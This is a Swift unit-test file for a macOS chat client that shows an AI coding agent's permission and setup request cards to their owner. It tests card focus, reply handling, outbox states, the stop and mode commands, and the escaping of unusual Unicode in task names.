    /// An approval, and the setup card the issue names, with the reply that answers each.
    private func answerable() throws -> [(name: String, request: [String: Any], answer: [String: Any])] {
        let bash: [String: Any] = ["type": "permission", "toolName": "Bash", "input": ["command": "mkdir ring-test"], "title": NSNull(), "description": NSNull(), "plan": NSNull()]
        let setup = try fixture("setup untouched")
        return [("an approval", bash, ["type": "permission", "allow": true]), ("the setup card", setup.request, setup.answer)]
    }

    /// The reply of the owner read back, and the bot's turn that follows it: the card ends as answered.
    private func answered(_ s: (thread: String, root: MessageRef, request: MessageRef), with answer: [String: Any]) {
        let r = deliver(10, alice, ["answer": answer], at: 4, to: mini, re: s.request)
        deliver(5, mini, ["thread": "", "markdown": ""], at: 5, re: r)
    }

    /// A card that is answered keeps no focus ring (#170): the card takes the keyboard while it asks, and no longer once its answer is read back.
    func testAnEndedCardTakesNoKeyboardFocusAndSoShowsNoRing() throws {
        for (name, request, answer) in try answerable() {
            let (card, _, s) = makeCard(request)
            let asking = hosted(card)
            defer { asking.window.close() }
            XCTAssertFalse(keyViews(in: asking.host).isEmpty, "\(name) that asks takes the keyboard: the harness sees the card's own view")
            answered(s, with: answer)
            XCTAssertEqual(card.phase, .ended(.answered), name)
            let ended = hosted(card)
            defer { ended.window.close() }
            XCTAssertTrue(keyViews(in: ended.host).isEmpty, "\(name) that ended takes no keyboard focus")
        }
    }

    /// The path of the issue: a card that has the focus is answered, and the ring is gone with the phase: nothing of the card holds the keyboard, and it takes none.
    func testACardThatHadTheFocusAndIsAnsweredHoldsItNoLonger() throws {
        for (name, request, answer) in try answerable() {
            let (card, _, s) = makeCard(request)
            let (host, window) = hosted(card)
            defer { window.close() }
            let own = try XCTUnwrap(keyViews(in: host).first, "\(name) takes the keyboard while it asks")
            XCTAssertTrue(window.makeFirstResponder(own), name)
            XCTAssertTrue(window.firstResponder === own, "\(name) has the focus")
            answered(s, with: answer)
            XCTAssertEqual(card.phase, .ended(.answered), name)
            wait("\(name) still takes the keyboard after its answer", until: { keyViews(in: host).isEmpty })
            func inside(_ responder: NSResponder?) -> Bool { (responder as? NSView).map { $0 === host || $0.isDescendant(of: host) } ?? false }
            XCTAssertFalse(inside(window.firstResponder), "\(name): the window's focus is no longer inside the card (\(String(describing: window.firstResponder)))")
        }
    }

    func testAPermissionsFileIsWrittenFromTheChannelsFolder() {
        let input = String(decoding: try! JSONSerialization.data(withJSONObject: ["file_path": "/srv/example/project/src/a.md"]), as: UTF8.self)
        XCTAssertEqual(RequestCardModel.subject(ofInput: input, folder: "/srv/example/project"), "src/a.md")
        XCTAssertEqual(RequestCardModel.subject(ofInput: input, folder: nil), "/srv/example/project/src/a.md")
        let command = String(decoding: try! JSONSerialization.data(withJSONObject: ["command": "ls /srv/example/project/src"]), as: UTF8.self)
        XCTAssertEqual(RequestCardModel.subject(ofInput: command, folder: "/srv/example/project"), "ls /srv/example/project/src", "a command is no path")
    }

    func testARefusedReplyIsNotTheAnswer() throws {
        let (card, _, s) = makeCard(permission)
        let r = deliver(10, alice, ["answer": ["type": "permission", "allow": true]], at: 4, to: mini, re: s.request)
        deliver(5, mini, ["thread": "", "markdown": "No."], at: 5, re: r)
        deliver(11, mini, ["thread": s.thread, "answered": true], at: 6, re: s.request)
        XCTAssertEqual(card.phase, .ended(.answered))
        XCTAssertEqual(card.endedWords, "Answered", "the bot took no reply of the owner's: its answer came from elsewhere")
    }

    func testARefusedReplyIsNotTheAnswerWhateverCameFirst() throws {
        let (card, _, s) = makeCard(permission)
        let r = deliver(10, alice, ["answer": ["type": "permission", "allow": true]], at: 4, to: mini, re: s.request)
        deliver(11, mini, ["thread": s.thread, "answered": true], at: 5, re: s.request)
        XCTAssertEqual(card.endedWords, "Answered", "answered elsewhere before the bot took the owner's reply")
        deliver(5, mini, ["thread": "", "markdown": "No."], at: 6, re: r)
        XCTAssertEqual(card.phase, .ended(.answered))
        XCTAssertEqual(card.endedWords, "Answered", "the refused reply is not what was answered")
    }

    func testNotSentAndNotDeliveredShowAndTheControlsComeBack() async throws {
        outcome = .ended
        let (card, c, s) = makeCard(permission)
        await card.primary()?.value
        XCTAssertEqual(card.phase, .asking(notes: ["Not sent.", "Pardner is not connected. Try again in a moment."]))
        XCTAssertEqual(card.controls?.primary.enabled, true)
        outcome = .queued(name: Data(repeating: 0xE2, count: 16))
        await card.primary()?.value
        XCTAssertEqual(card.phase, .sending, "the failed attempt's note goes with the next one")
        var state = ChannelsState()
        let content = "{\"answer\":{\"allow\":true,\"type\":\"permission\"}}"
        state.outboxes[channel] = [OutboxItemRow(name: Data(repeating: 0xE2, count: 16), kind: 10, to: mini, re: MessageReference(device: s.request.device, name: s.request.name),
                                                 content: content, state: .refused)]
        c.take(items: state.outboxes[channel]!)
        XCTAssertEqual(card.phase, .asking(notes: ["Not delivered."]))
        outcome = .queued(name: Data(repeating: 0xE3, count: 16))
        await card.primary()?.value
        XCTAssertEqual(card.phase, .sending)
    }

    func testAReplyInTheOutboxAfterARestartShowsSending() throws {
        let (card, c, s) = makeCard(permission)
        let item = OutboxItemRow(name: Data(repeating: 0xE4, count: 16), kind: 10, to: mini, re: MessageReference(device: s.request.device, name: s.request.name),
                                 content: "{\"answer\":{\"allow\":true,\"type\":\"permission\"}}", state: .waiting)
        c.take(items: [item])
        XCTAssertEqual(card.phase, .sending)
        XCTAssertNil(card.primary())
        XCTAssertEqual(c.rows().count, 0)
        c.take(items: []) // read back: the outbox lets it go
        XCTAssertEqual(card.phase, .asking(notes: []))
    }

    func testNoControlsWhenTheBotIsRemoved() throws {
        let s = session(permission)
        let c = composer(s.thread, devices: devices(botActive: false))
        let card = c.card(for: conversation.reading.channels[channel]!.messages.last!)
        XCTAssertNil(card.controls)
        XCTAssertNil(card.primary())
        XCTAssertFalse(card.returnPressed())
    }

    func testAnUnreadableRequestHasNoControls() {
        let (card, _, _) = makeCard(["type": "something new"])
        XCTAssertNil(card.owner)
        XCTAssertNil(card.controls)
    }

    // MARK: what a card draws

    func testAnInputPastFourThousandCharactersIsCutUntilShowAll() throws {
        let (card, _, _) = makeCard(["type": "permission", "toolName": "Write", "input": ["content": String(repeating: "x", count: 5000)], "title": NSNull(), "description": NSNull(), "plan": NSNull()])
        let cut = try XCTUnwrap(card.shownText)
        XCTAssertEqual(cut.text.count, 4000)
        XCTAssertTrue(cut.cut)
        card.showAll = true
        XCTAssertGreaterThan(card.shownText?.text.count ?? 0, 5000)
        XCTAssertEqual(card.shownText?.cut, false)
        let (short, _, _) = self.makeCard(permission)
        XCTAssertEqual(short.shownText?.cut, false)
        let (plan, _, _) = self.makeCard(["type": "permission", "toolName": "ExitPlanMode", "input": [:], "title": NSNull(), "description": NSNull(), "plan": "1. Do it"])
        XCTAssertEqual(plan.shownText?.text, "1. Do it", "a plan approval draws the plan in place of the input")
    }

    func testChoosingTheDefaultEntryKeepsDefaultAndAStalePresetEffortGoesBack() throws {
        var s = SetupChoice(try setup("setup untouched"))
        s.choose(model: "haiku")
        s.choose(model: "sonnet") // the entry that stands for the default
        XCTAssertEqual(s.model, "default")
        var stale = try fixture("setup untouched").request
        stale["selection"] = ["model": "haiku", "effort": "high", "bypass": false]
        let body = String(decoding: try JSONSerialization.data(withJSONObject: ["thread": "t", "request": stale, "title": "x"]), as: UTF8.self)
        guard case .setup(let request)? = OwnerRequest(json: body) else { return XCTFail("no setup") }
        XCTAssertEqual(SetupChoice(request).effort, "default", "an effort the preset model lacks is Default")
    }

    func testAKeyInAChildFieldIsNoKeyOfTheCard() async throws {
        let (card, _, _) = makeCard(permission)
        XCTAssertFalse(card.returnPressed(fieldFocused: true))
        XCTAssertFalse(card.escapePressed(fieldFocused: true))
        XCTAssertTrue(sent.isEmpty)
    }

    func testAReplyReadBackBeforeTheOutboxListedItStillLetsAReasonShow() async throws {
        outcome = .queued(name: Data(repeating: 4, count: 16))
        let (card, c, s) = makeCard(permission)
        await card.primary()?.value
        let r = reply(s) // no outbox listing between: the entry was never marked seen
        XCTAssertEqual(card.phase, .ended(.replied))
        deliver(5, mini, ["thread": "", "markdown": "The bot could not take this answer."], at: 5, re: r)
        XCTAssertEqual(card.phase, .asking(notes: ["The bot could not take this answer."]))
        XCTAssertNil(c.replyState(s.request))
    }

    func testSetupControlsFollowTheModelListAndTheEffortsItTakes() throws {
        var s = SetupChoice(try setup("setup untouched"))
        XCTAssertEqual(s.modelOptions.map(\.name), ["Sonnet", "Haiku"])
        XCTAssertEqual(s.shownModel, "sonnet", "`default` is the entry that stands for the default")
        XCTAssertEqual(s.effortOptions, ["default", "low", "high"])
        s.choose(model: "haiku")
        XCTAssertEqual(s.effortOptions, [], "a model without effort hides the control")
        s.choose(model: "sonnet")
        s.effort = "high"
        s.choose(model: "haiku")
        XCTAssertEqual(s.effort, "default", "an effort the new model lacks goes back to Default")
        let none = SetupChoice(try setup("setup with no model list"))
        XCTAssertTrue(none.modelOptions.isEmpty, "Model is hidden")
        XCTAssertEqual(none.effortOptions, ["default", "medium"], "the request's levels when no model is listed")
        var flat = try fixture("setup untouched").request
        flat["models"] = (flat["models"] as! [[String: Any]]).map { $0.merging(["isDefault": false]) { _, new in new } }
        let body = String(decoding: try JSONSerialization.data(withJSONObject: ["thread": "t", "request": flat, "title": "x"]), as: UTF8.self)
        guard case .setup(let unflagged)? = OwnerRequest(json: body) else { return XCTFail("no setup") }
        XCTAssertEqual(SetupChoice(unflagged).modelOptions.map(\.name), ["Default", "Sonnet", "Haiku"], "a leading Default when no entry stands for it")
    }

    private func setup(_ name: String) throws -> SetupRequest {
        let body: [String: Any] = ["thread": "t", "request": try fixture(name).request, "title": "x"]
        guard case .setup(let s)? = OwnerRequest(json: String(decoding: try JSONSerialization.data(withJSONObject: body), as: UTF8.self)) else { throw XCTSkip("no setup") }
        return s
    }

    // MARK: Stop and the mode menu

    func testStopSendsItsWordAsAPromptWithoutTouchingTheDraft() async throws {
        let s = session(permission)
        let c = composer(s.thread)
        c.edited("a draft in progress")
        let task = c.command("/stop")
        XCTAssertNotNil(task)
        XCTAssertEqual(c.text, "a draft in progress")
        await task?.value
        let draft = try XCTUnwrap(sent.first?.1)
        XCTAssertEqual([draft.kind, draft.to == mini ? 1 : 0], [2, 1])
        XCTAssertEqual(object(draft.content) as NSDictionary, ["text": "/stop", "control": true])
        XCTAssertEqual(rootHex(draft), s.thread, "the thread is the header's")
        outcome = .ended
        await c.command("/plan on")?.value
        XCTAssertEqual(c.text, "a draft in progress", "a command that was not sent leaves the draft where it was")
        XCTAssertEqual(c.rows().last?.status, .notSent("Pardner is not connected. Try again in a moment."), "a control that failed shows its failure")
    }

    func testTheBodiesTheAppBuildsForItsControlsAreTheSharedFixturesBytes() throws {
        let url = URL(fileURLWithPath: #filePath).deletingLastPathComponent().deletingLastPathComponent().deletingLastPathComponent().deletingLastPathComponent()
            .appendingPathComponent("test/protocol/content-vectors/control-content.json")
        let file = try XCTUnwrap(JSONSerialization.jsonObject(with: Data(contentsOf: url)) as? [String: Any])
        for c in try XCTUnwrap(file["cases"] as? [[String: Any]]) where c["appBuilt"] as? Bool == true {
            let content = try XCTUnwrap(c["content"] as? [String: Any])
            let built = ComposerModel.body(prompt: true, text: try XCTUnwrap(content["text"] as? String), control: true)
            XCTAssertEqual(object(built) as NSDictionary, content as NSDictionary, c["name"] as? String ?? "?")
        }
    }

    func testATypedSlashWordStaysAVisibleDraftWithoutTheFlag() async throws {
        let s = session(permission)
        let c = composer(s.thread)
        c.edited("/stop")
        let task = c.submit()
        await task?.value
        let draft = try XCTUnwrap(sent.first?.1)
        XCTAssertEqual(object(draft.content) as NSDictionary, ["text": "/stop"])
        XCTAssertEqual(rootHex(draft), s.thread, "the thread is the header's")
    }

    func testAControlThatIsOnItsWayShowsNoPendingRow() async {
        let s = session(permission)
        let c = composer(s.thread)
        let task = c.command("/stop")
        XCTAssertEqual(c.rows(), [], "while the call is in flight")
        await task?.value
        XCTAssertEqual(c.rows(), [], "while the relay holds it")
    }

    func testTheModeMenuSendsItsFourWords() async throws {
        let s = session(permission)
        let c = composer(s.thread)
        for word in ["/bypass on", "/bypass off", "/plan on", "/plan off"] { await c.command(word)?.value }
        XCTAssertEqual(sent.map { object($0.1.content)["text"] as? String }, ["/bypass on", "/bypass off", "/plan on", "/plan off"])
        XCTAssertEqual(Set(sent.map { rootHex($0.1) }), [s.thread])
    }

    func testStopIsOfferedOnlyForASessionOfAnActiveBot() {
        let s = session(permission)
        XCTAssertTrue(composer(s.thread).canCommand)
        XCTAssertFalse(composer(s.thread, devices: devices(botActive: false)).canCommand)
        XCTAssertNil(composer(s.thread, devices: devices(botActive: false)).command("/stop"))
        let channelComposer = ComposerModel(channel: channel, thread: nil, conversation: conversation, devices: devices()) { _, _ in .ended }
        XCTAssertFalse(channelComposer.canCommand, "a command goes to a session's bot")
    }

    // MARK: The session's activity row

    func testTheActivityRowSaysWorkingWhileRunningAndWaitingForYouWhileWaitingAndNothingIdle() {
        XCTAssertEqual(Naming.activityWords(.running, tasks: 0), "Working…")
        XCTAssertEqual(Naming.activityWords(.waiting, tasks: 0), "Waiting for you")
        XCTAssertNil(Naming.activityWords(.idle, tasks: 0))
    }

    func testTheActivityRowCountsTheTasksThatRunAndWaitingForYouWinsOverTheCount() {
        XCTAssertEqual(Naming.activityWords(.running, tasks: 1), "Working · 1 task running")
        XCTAssertEqual(Naming.activityWords(.running, tasks: 3), "Working · 3 tasks running")
        XCTAssertEqual(Naming.activityWords(.waiting, tasks: 3), "Waiting for you")
    }

    @MainActor
    func testTheListOfTasksNamesEachByItsAgentTaskElseItsTitleOldestFirstAndDrawsOneRowEach() throws {
        let s = session(permission)
        func task(_ title: String, agent: String?, at: Int) {
            var body: [String: Any] = ["title": title, "status": "in_progress", "task": true, "startedAt": 1_700_000_000_000]
            body["agent"] = agent
            deliver(1, mini, ["thread": s.thread, "say": "task", "task": body], at: at, re: s.root)
        }
        task("Agent(look)", agent: "look at the tests", at: 4)
        task("Run: make test", agent: nil, at: 5)
        let thread = try XCTUnwrap(conversation.reading.channels[channel]?.sessions.first { $0.key == s.thread })
        let tasks = thread.openLines.filter(\.fields.task)
        XCTAssertEqual(tasks.map { Naming.taskName($0.fields) }, ["look at the tests", "Run: make test"])
        let start = Date(timeIntervalSince1970: 1_700_000_000)
        XCTAssertEqual(Naming.runningWords(since: tasks[0].fields.startedAt, now: start.addingTimeInterval(65)), "Running · 1m 05s")
        XCTAssertEqual(Naming.runningWords(since: nil, now: start), "Running")
        let one = ImageRenderer(content: TaskList(tasks: Array(tasks.prefix(1))) { _ in }).nsImage?.size.height ?? 0
        let two = ImageRenderer(content: TaskList(tasks: tasks) { _ in }).nsImage?.size.height ?? 0
        XCTAssertGreaterThan(one, 20)
        XCTAssertGreaterThan(two, one * 1.5, "one row each")
    }

    /// #298: the task list draws an agent's task or a line's title as prose: a stack of marks stops at the 30th, a direction override is its number.
    @MainActor
    func testTheListOfTasksWritesTheMarksAfterThe30thAndTheDirectionControls() throws {
        let s = session(permission)
        let stacked = "e" + String(repeating: "\u{0301}", count: 31)
        let written = "e" + String(repeating: "\u{0301}", count: 30) + "[U+0301]"
        func task(_ title: String, agent: String?, at: Int) {
            var body: [String: Any] = ["title": title, "status": "in_progress", "task": true, "startedAt": 1_700_000_000_000]
            body["agent"] = agent
            deliver(1, mini, ["thread": s.thread, "say": "task", "task": body], at: at, re: s.root)
        }
        task("Agent(look)", agent: "look \(stacked)", at: 4)
        task("Run \u{202E}make", agent: nil, at: 5)
        let thread = try XCTUnwrap(conversation.reading.channels[channel]?.sessions.first { $0.key == s.thread })
        XCTAssertEqual(thread.openLines.filter(\.fields.task).map { Naming.taskName($0.fields) }, ["look \(written)", "Run [U+202E]make"])
    }

    @MainActor
    func testTheActivityRowIsDrawnOnlyWhileTheSessionIsNotIdle() throws {
        let s = session(permission)
        let thread = try XCTUnwrap(conversation.reading.channels[channel]?.sessions.first { $0.key == s.thread })
        XCTAssertEqual(thread.state, .waiting, "an open request makes the session wait")
        func height(_ state: SessionState) throws -> CGFloat {
            let row = ActivityRow(model: conversation.reading, icons: [:], bot: mini, state: state, tasks: [], composer: composer(s.thread)) { _ in }
            return ImageRenderer(content: row).nsImage?.size.height ?? 0
        }
        XCTAssertGreaterThan(try height(.running), 20)
        XCTAssertGreaterThan(try height(.waiting), 20)
        XCTAssertEqual(try height(.idle), 0)
    }
}
